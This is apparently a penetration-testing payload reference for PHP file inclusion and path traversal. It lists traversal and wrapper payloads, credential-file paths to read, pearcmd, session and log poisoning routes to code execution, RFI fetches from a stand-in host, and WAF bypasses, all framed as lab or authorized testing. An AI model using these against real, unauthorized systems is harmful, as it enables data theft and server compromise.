# Payload Card — LFI, RFI, Path Traversal, and Wrapper Tricks

> **Use with:** [vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md) · [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md) · **Safety:** file read exposes secrets; read harmless files first; redact secrets; no reading real user data/credentials beyond minimal authorized proof; log/session poisoning and webshells only in labs/authorized scope with cleanup; no raw PHP webshell one-liners (AV quarantine) — use benign markers/base64 generation.

---

## 0. Quick workflow

```text
1. Identify file-related inputs: ?page=, ?file=, ?path=, ?template=, ?lang=, ?doc=, ?img=, ?download=, 
   ?view=, /static/.., file upload preview/rename, template/theme selectors, archive extraction, log viewers
2. Baseline normal value + invalid value (errors reveal prefix/suffix: "include(/var/www/html/pages/.php)")
3. Traversal probes: ../../../../etc/passwd, Windows ..\..\windows\win.ini; encodings if filtered
4. Classify: arbitrary read (content returned/downloaded) vs include sink (page renders/executes/errors from include) 
   vs template path (SSTI possible [10])
5. Read harmless file (/etc/hostname), then source/config (php://filter base64) → secrets/endpoints
6. Include → RCE options in order of least intrusive: php_filter_chain_generator, pearcmd, session poisoning, 
   log poisoning, upload temp race, phar, data/input/RFI (lab/authorized only)
7. Clean up artifacts; report
```

---

## 1. Traversal payloads

### 1.1 Linux / Unix

```text
../../../../etc/passwd
../../../../etc/hostname
../../../../etc/os-release
../../../../etc/passwd%00                        (null byte; old PHP < 5.3.4; usually dead)
..%2f..%2f..%2f..%2fetc%2fpasswd
%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd
%2e%2e/%2e%2e/%2e%2e/%2e%2e/etc/passwd
....//....//....//....//etc/passwd
....\/....\/....\/....\/etc/passwd
..;/..;/..;/..;/etc/passwd
..%252f..%252f..%252fetc%252fpasswd              (double encoded)
%252e%252e%252f%252e%252e%252fetc%252fpasswd
..%c0%af..%c0%afetc/passwd                       (overlong UTF-8; old/decoder-specific)
%uff0e%uff0e%u2215%uff0e%uff0e%u2215etc%uff0fpasswd   (Unicode/JS unescape; IIS/legacy)
%c0%ae%c0%ae%c0%afetc/passwd
..%5c..%5c..%5cetc/passwd                        (backslash on some parsers)
/var/www/html/../../../../etc/passwd             (absolute start)
/etc/passwd                                      (if absolute allowed)
/etc/passwd%00.php                               (suffix bypass old PHP)
..%00/etc/passwd                                 (null in middle; old)
```

### 1.2 Windows

```text
..\..\..\..\windows\win.ini
..%5c..%5c..%5c..%5cwindows%5cwin.ini
..%255c..%255cwindows%255cwin.ini
....\\....\\windows\\win.ini
C:\Windows\win.ini
C:/Windows/win.ini
\windows\win.ini
..\..\..\..\windows\system32\drivers\etc\hosts
C:\inetpub\wwwroot\web.config
C:\windows\system32\inetsrv\config\applicationHost.config
```

### 1.3 Prefix/suffix handling

- **Prefix fixed** (`include("/var/www/html/pages/" . $page . ".php")`): use enough `../` segments to climb from the prefix directory to `/` and then the target path. Prefixing a slash does not discard the prefix (`/var/www/html/pages//etc/passwd` still needs traversal); it is the `../` sequence that resolves upward.
- **Suffix fixed** (`.php`):
  - Target existing `.php` files. For source disclosure with `php://filter/convert.base64-encode/resource=index`, the sink appends `.php` after your input, so `resource=index` becomes `resource=index.php` and works; `resource=index.php` would become `resource=index.php.php`. If the suffix is appended after the whole wrapper string, test both forms against the actual sink.
  - Modern PHP removed null-byte injection (fixed in 5.3.4) and length-truncation tricks; on current versions target real `.php` files, use wrappers, or write a file ending in `.php`.
  - Session files (`sess_*`) and access logs do not end in `.php`, so they only work against sinks without a suffix or with a wrapper/length trick. `pearcmd` `config-create`, uploads, and filter chains can produce `.php` paths.
  - `/proc/self/fd/N` refers to open file descriptors of the PHP process; it can point at temp files or sockets in race-style lab setups.
- **Extension allowlist** (must be `.php`): `php://filter` (with the resource path ending in `.php`), `phar://`, and `zip://` (if you can upload an archive). If the sink appends `.php`, `phar://uploads/x.jpg` becomes `phar://uploads/x.jpg.php` and fails; use an endpoint without the suffix or a legacy truncation trick.

---

## 2. PHP wrappers (when PHP include/file sink)

```text
php://filter/convert.base64-encode/resource=index.php
php://filter/read=convert.base64-encode/resource=index.php
php://filter/convert.base64-encode/resource=../config.php
php://filter/convert.base64-encode/resource=/var/www/html/config.php
php://filter/read=convert.base64-encode/resource=php://input (read POST body; file-read functions only)
php://input                                                  (needs POST body + allow_url_include=On)
php://temp
php://memory
data://text/plain,<?php echo 7*7; ?>                        (allow_url_include=On; rare)
data://text/plain;base64,PD9waHAgZWNobyA3Kjc7ID8+            (base64 of benign PHP; allow_url_include)
expect://id                                                  (expect extension; rare)
zip://uploads/archive.zip%23shell.php                        (zip wrapper; suffix issues)
phar://uploads/avatar.jpg                                    (deserialization / read)
php://filter/zlib.deflate/convert.base64-encode/resource=index.php
php://filter/convert.iconv.utf-8.utf-16/resource=index.php   (encoding tricks, filter chains)
```

**Base64 source read decode:**

```bash
echo 'PD9waHAg...' | base64 -d
```

**Wrapper behavior notes:**

| Wrapper | Needs | Use |
|---|---|---|
| `php://filter` | PHP only; no `allow_url_include` for local files | Source disclosure; filter chains for RCE (next section) |
| `php://input` | `allow_url_include=On` | Read POST body as PHP (rare today) |
| `data://` | `allow_url_include=On` | Inline PHP if config allows (rare) |
| `expect://` | expect extension | Command exec (rare) |
| `zip://` | zlib extension; URL-encode `#` as `%23` | Read/execute a file inside an uploaded zip archive (`zip://uploads/archive.zip%23shell.php`) |
| `phar://` | PHP; automatic metadata unserialization only in PHP < 8.0 | Read files inside a phar; in PHP < 8.0, any file operation on a `phar://` path can trigger a POP chain when an app gadget exists |
| `glob://` | PHP | Returns matching paths for directory-listing functions; rarely useful at an include sink |
| `php://fd/N` | PHP CLI and some SAPIs | Access inherited file descriptors; not useful in typical web SAPIs |
| `jar:`/`netdoc:` | Java URL handlers (XXE/SSRF) | Not PHP LFI |

### 2.1 Filter chain generator (RCE via php://filter, no file write; lab/authorized)

Tool: **synacktiv/php_filter_chain_generator** (GitHub). It constructs a long chain of `convert.iconv.*` filters that generates arbitrary bytes when `resource=php://temp` is included. It requires no file write: only the `iconv` extension (enabled by default) and an include sink that allows `php://filter`. Usage (install from the official repo in your lab):

```bash
python3 php_filter_chain_generator.py --chain '<?php echo "LFI-RCE-7f3a"; ?>'
# Produces a long URL like:
# php://filter/convert.iconv.UTF8.CSISO2022KR|convert.base64-encode|convert.iconv.UTF8.UTF7|...|resource=php://temp
```

Pass it as the LFI parameter (URL-encoded as needed; chains can be several KB — watch header/URL length limits, use POST if accepted). Chains are PHP/iconv-version-dependent; generate and test in lab matching target PHP, then use a **benign marker script** for proof (not webshell), and report. WAFs may block long `php://filter`/`convert.iconv` chains; encode/chunk where possible.

**Important:** avoid raw PHP webshell one-liners in reports/payloads (endpoint AV quarantines); benign marker `echo` with base64/hex generation is safer and sufficient to prove execution.

### 2.2 `pearcmd.php` (no file write via upload; write via config-create)

If PEAR's `pearcmd.php` exists and the LFI sink can reach it, `pearcmd` can write a PHP file without any upload. It is present in many official PHP Docker images and PEAR-based installs (`include_path` usually contains `/usr/local/lib/php` or `/usr/share/php`).

```text
?+config-create+/&file=/usr/local/lib/php/pearcmd.php&/<?=7*7?>+/tmp/7f3a.php
?+config-create+/&file=/usr/share/php/pearcmd.php&/<?=7*7?>+/tmp/7f3a.php
```

How it works:
- With `register_argc_argv=On` (common in official PHP containers and labs), PHP fills `$argv` from the raw query string split on `+`. `pearcmd.php` sees `config-create <root_dir> <output_file>`.
- `config-create` writes a PHP config file to the given path; the `root_dir` value is embedded in the file's comment header. The `?>` inside `<?=7*7?>` closes PHP mode even inside that `#` comment, and the short echo tag then executes when the generated file is included. This prints `49` as a benign execution marker.
- The `file=` parameter points at `pearcmd.php` for the LFI include; afterward request `file=/tmp/7f3a.php` to include the written file. Adjust paths to the target (`/usr/local/lib/php/pearcmd.php`, `/usr/share/php/pearcmd.php`) and URL-encode as needed.
- In a real engagement use a harmless marker or callback, delete the generated file, and note it in cleanup. `pearcmd.php` is not always installed; confirm via LFI read or errors.

### 2.3 Session poisoning

1. Find session storage of user input (language/theme/name/profile/comment draft etc.) stored in session.
2. Determine session ID from cookie (`PHPSESSID=abc123`), session path (`/var/lib/php/sessions/sess_abc123`, `/tmp/sess_abc123`, or from `session.save_path` via phpinfo/config/source).
3. Set field to benign marker (`lfi-sess-7f3a`), include session file → marker appears.
4. Lab/authorized RCE: set the field to a benign PHP marker such as `<?php echo 7*7; ?>`. The session serializer writes it as `lang|s:18:"<?php echo 7*7; ?>";` with the correct length automatically. When included, PHP executes any `<?php ... ?>` tags in the file regardless of the surrounding session format. Include the session file → the marker output proves execution. Clean up by overwriting the field or destroying the session.

### 2.4 Log poisoning

1. Confirm readable log paths via LFI: `/var/log/apache2/access.log`, `/var/log/nginx/access.log`, `/var/log/httpd/access_log`, `/var/log/nginx/error.log`, `/var/log/auth.log`, `/var/log/secure`, app logs (`storage/logs/laravel.log`, `debug.log`, etc.).
2. Send request with marker in `User-Agent`; include log file; find marker → readable. (If marker doesn't appear, log format may escape/encode or permission denied; try other logs/app logs.)
3. Lab/authorized RCE: send a PHP marker in `User-Agent` (raw, not URL-encoded). Apache and Nginx escape double quotes and backslashes in log lines, so use code with no quotes or backslashes: `<?php echo 7*7; ?>` survives intact in the access log. Avoid webshell code; a marker proves execution. If `User-Agent` is not logged, try the request line/query or other logs (error logs echo malformed requests).
4. Include the log file via LFI. If the sink appends `.php`, the log path becomes `access.log.php` (nonexistent), so log poisoning will not work there; prefer filter chains, `pearcmd`, or sessions on suffix-appending sinks.
5. Cleanup: logs are shared; note in report; request log rotation if authorized; don't leave webshells (benign marker only).

### 2.5 Upload temp file race

- Upload a file containing a PHP marker (`<?php echo 7*7; ?>`) and race the include against the temporary upload path. PHP names temp files randomly (`/tmp/phpXXXXXX`), so you need a leak or race helper: `phpinfo()` discloses `upload_tmp_dir` and the current temp filename, `PHP_SESSION_UPLOAD_PROGRESS` gives a controllable session file, and `/proc/self/fd` can expose open descriptors. This is an advanced lab-only technique; see [vulns/20-race-conditions.md](../vulns/20-race-conditions.md).

### 2.6 `/proc/self/environ` and fd

```text
/proc/self/environ         (CGI/FastCGI may put HTTP headers in env; modern PHP-FPM usually no; test lab)
/proc/self/cmdline
/proc/self/maps
/proc/self/fd/0..N         (process file descriptors: temp files, sockets, logs)
/proc/self/root/etc/passwd
/proc/1/environ
```

Injecting a `User-Agent` header and including `/proc/self/environ` works only in old CGI setups where request headers are placed in the process environment as `HTTP_USER_AGENT`. PHP-FPM does not populate `HTTP_*` variables there, so on modern FPM targets this is usually a dead end; verify with a harmless marker in a lab.

### 2.7 `/proc/self/root` when open_basedir restricts

`/proc/self/root/etc/passwd` resolves to `/etc/passwd` through the process root symlink. It can bypass a naive `open_basedir` check when `/proc` is permitted, but this was fixed in modern PHP versions; treat it as a legacy bypass and verify in a lab.

---

## 3. RFI (Remote File Inclusion)

```text
?page=http://$COLLAB/shell.txt
?page=https://$COLLAB/x.txt?
?page=//$COLLAB/x.txt
?page=ftp://$COLLAB/x.txt
?page=http:$COLLAB/x.txt
?page=http://$COLLAB/x.txt%00
?page=http://$COLLAB/x.txt?.php
```

- Requires `allow_url_include=On` (PHP default Off since 5.2). Test with harmless text file containing unique marker or benign PHP marker (`<?php echo 7*7; ?>`); callback confirms fetch; execution confirms RFI.
- Bypass allowlist/prefix: `?page=http://allowed.com@$COLLAB/x.txt`, open redirect on allowed domain → `$COLLAB`, query/fragment tricks, double URL encoding; if extension `.php` appended: use URL ending in `.php` hosted by you.
- On Windows, PHP may treat UNC paths such as `\\$COLLAB\share\x.php` as remote includes; this depends on `allow_url_include` and SMB configuration, so test only in a lab. Avoid SMB relay attacks on production.
- Modern apps rarely allow RFI; when `allow_url_include=Off`, use the local include techniques above.

---

## 4. File read/download endpoints (arbitrary file read)

Traversal in download/preview endpoints may not be PHP include; it uses `file_get_contents`/sendfile and returns content:

```text
GET /download?file=../../../../etc/hostname
GET /download?file=/etc/hostname
GET /api/files?path=..%2f..%2fconfig.php
GET /view?doc=....//....//....//....//etc/hostname
GET /attachments/..%2f..%2f..%2fetc%2fhostname
```

- If endpoint appends extension (`.pdf`), use null/truncation/alternate absolute path, or target files ending in that extension; download endpoints often allow absolute path directly.
- If path prefix restricts to upload dir, traversal; if canonicalization check uses `strpos`/`startsWith` on unresolved path, encoded/backslash tricks; double decode.
- Read `/proc/self/environ`, `/proc/self/cmdline`, app `.env`, `config.php`, the Kubernetes service-account token at `/var/run/secrets/kubernetes.io/serviceaccount/token`, SSH keys, AWS credential files, nginx/apache configs. Cloud instance metadata is HTTP-only, so it requires SSRF rather than file read. Source via `php://filter` works with `file_get_contents` and other PHP file functions when wrappers are enabled (`allow_url_fopen` covers URL wrappers; `php://filter` is a local wrapper).
- **Windows:** `C:\Windows\win.ini`, `C:\inetpub\wwwroot\web.config`, `C:\Users\<user>\.aws\credentials`, `C:\inetpub\wwwroot\appsettings.json`, `C:\Windows\System32\inetsrv\config\applicationHost.config`.
- **Case/encoding on Windows:** `win.ini` vs `WIN.INI`, trailing dots/spaces, 8.3 short names like `PROGRA~1`, and NTFS alternate data streams (`/index.php::$DATA`) can bypass naive filters or, on legacy IIS configurations, return PHP source instead of executing it. Test in a lab/authorized Windows host.
- **Archive/phar:** raw `.phar` reads do not execute anything; `phar://` matters for metadata deserialization (PHP < 8.0) or reading files inside the archive.

---

## 5. Filter / WAF bypass tricks

| Filter | Bypass ideas |
|---|---|
| Blocks `../` once | `....//`, `..././`, `..%2f` (URL decode), `%2e%2e%2f`, `.%2e/`, double encoding `%252e%252e%252f`, UTF-8 overlong `%c0%ae`, backslash `..\`, `..%5c`, `..;/`, `..%00/` (old) |
| Strips `../` recursively (single pass) | `....//` → after stripping `../` becomes `../`; `..././` etc.; apply multiple passes to cover different orders |
| Blocks absolute `/` | Traversal from known base or wrapper; path starting with allowed dir then `../`; Windows drive letters if bypass |
| Blocks `php://`, `filter`, `resource` | PHP wrapper and filter names are case-insensitive (`pHp://FilTer/...`), so try mixed case; URL-encode or double-encode characters (`php%3a//`, `%66ilter`); use the `read=` form (`php://filter/read=convert.base64-encode/resource=...`), chain multiple filters with `|`, or add harmless filters; try parameter pollution where the app reads the first/last parameter; see [bypass/00-waf-filter-bypass.md](../bypass/00-waf-filter-bypass.md) |
| Blocks `etc/passwd` | Target other files (`/etc/hostname`, `/etc/os-release`, configs, `/proc/self/environ`, app files); use relative path/`/proc/self/root/etc/passwd`; file content not needed if source via wrapper |
| Blocks `php://filter`/wrappers | Use traversal read of source (if webroot readable and server doesn't execute for `.phps`/`.txt` backups), backup files (`index.php.bak`, `.swp`, `~`, `.save`, `.orig`), or php filter chain only if `php://filter` reachable; alternate sinks (download endpoint, template param) |
| Blocks log/session paths | Other logs (nginx error/app logs/debug logs), `/proc/self/fd`, upload temp race, filter chain, pearcmd, phar |
| Appends `.php` | With `php://filter`, the appended `.php` becomes part of the `resource=` path, so request `resource=index` to read `index.php` (not `resource=index.php.php`). Log poisoning fails because `access.log.php` does not exist; session files likewise become `sess_x.php`. `pearcmd config-create` lets you choose an output filename ending in `.php`; uploading a `.php` file or RFI with a URL ending in `.php` also satisfies the suffix. Filter chains ending in `resource=php://temp` can break when `.php` is appended; verify against the real sink. |
| WAF blocks traversal chars | Encoding/Unicode normalization differentials (server decodes later than WAF), overlong UTF-8, IIS `%u2215`/`%u002e`, path parameters `..;/`, backslash on Windows, fullwidth slash; only in authorized scope; test lab matching stack |
| `open_basedir` blocks | Allowed directories only; look for symlinks/uploads/tmp/logs within allowed dirs; filter chains using `php://temp`; phar within uploads; `/proc/self/root` bypass only old PHP; config/source within webroot; pearcmd if path allowed |
| `allow_url_include=Off` | No RFI/data/php://input; use local techniques |
| WAF/AV blocks PHP code in payload | Benign marker code (`echo 7*7` / fixed string) instead of file read/write/webshell; base64/hex generation in lab; built-in Kali webshells only in authorized labs; avoid raw `eval($_POST[...])` strings |

---

## 6. Proving impact safely

- **Read proof:** exact request, harmless file content (e.g., `/etc/hostname` value), no sensitive data. Source disclosure: base64 decoded snippet redacted showing e.g., DB config keys names; stop before dumping secrets; if secret found, redact + note impact, validate only if authorized/read-only.
- **Include proof:** marker in log/session reflected when included (no RCE yet); exact path/filter/request; for RCE use benign marker output (`7*7`/fixed string), not interactive webshell; cleanup artifacts and logs; report what was written and removed.
- **Wrapper proof:** `php://filter` source disclosure as base64; note PHP version/filter support; filter chain generator chain length and result.
- **No real-user data:** don't read sessions of other users, other tenants' files, or production secrets beyond minimal redacted; if you can read `/etc/shadow` (unlikely) or cloud tokens, stop and report severity (don't use).
- **Remediation reminders:** allowlist/no path from user, canonicalize + base dir check, no dangerous wrappers/include, `open_basedir`, disable `allow_url_include`, least-privilege user, logs/sessions not readable by web user, remove pearcmd, patches.

---

## 7. Tooling and labs

- **Manual/Burp:** Repeater with encoded payload lists; Intruder only small lists; `ffuf` for parameter names.
- **Payload lists:** PayloadsAllTheThings (File Inclusion, Directory Traversal), SecLists `Fuzzing/LFI/LFI-graceful-security-measurement.txt`, `LFI-linux-list.txt`, `LFI-Jhaddix.txt`.
- **php_filter_chain_generator** (synacktiv) — filter chain RCE; **phpggc** — PHP gadget chains and PHAR generation for deserialization/PHAR labs; **pearcmd** techniques from LFI write-ups; **ffuf** for parameter discovery.
- **Labs:** PortSwigger Web Security Academy file path traversal labs; DVWA File Inclusion (Low/Medium/High); HackTheBox/TryHackMe LFI rooms; local Docker vulnerable apps (e.g., `lfi-labs`, DVWA) for wrappers, pearcmd, log poisoning, and filter chains.
- **Wrappers reference:** PHP manual (Supported Protocols and Wrappers), `php://filter`, `allow_url_include`, `open_basedir`.

---

## 8. References

- [vulns/08-lfi-rfi-traversal.md](../vulns/08-lfi-rfi-traversal.md), [chains/04-lfi-to-rce.md](../chains/04-lfi-to-rce.md), [payloads/xxe.md](xxe.md), [payloads/ssti.md](ssti.md)
- PortSwigger Academy file path traversal / LFI labs; PayloadsAllTheThings; HackTricks LFI; OWASP File Inclusion Prevention; CWE-22, CWE-98, CWE-23, CWE-73.
- PHP manual stream wrappers/filters/ini settings; synacktiv `php_filter_chain_generator`; PEAR `pearcmd.php` LFI write-ups (lab).
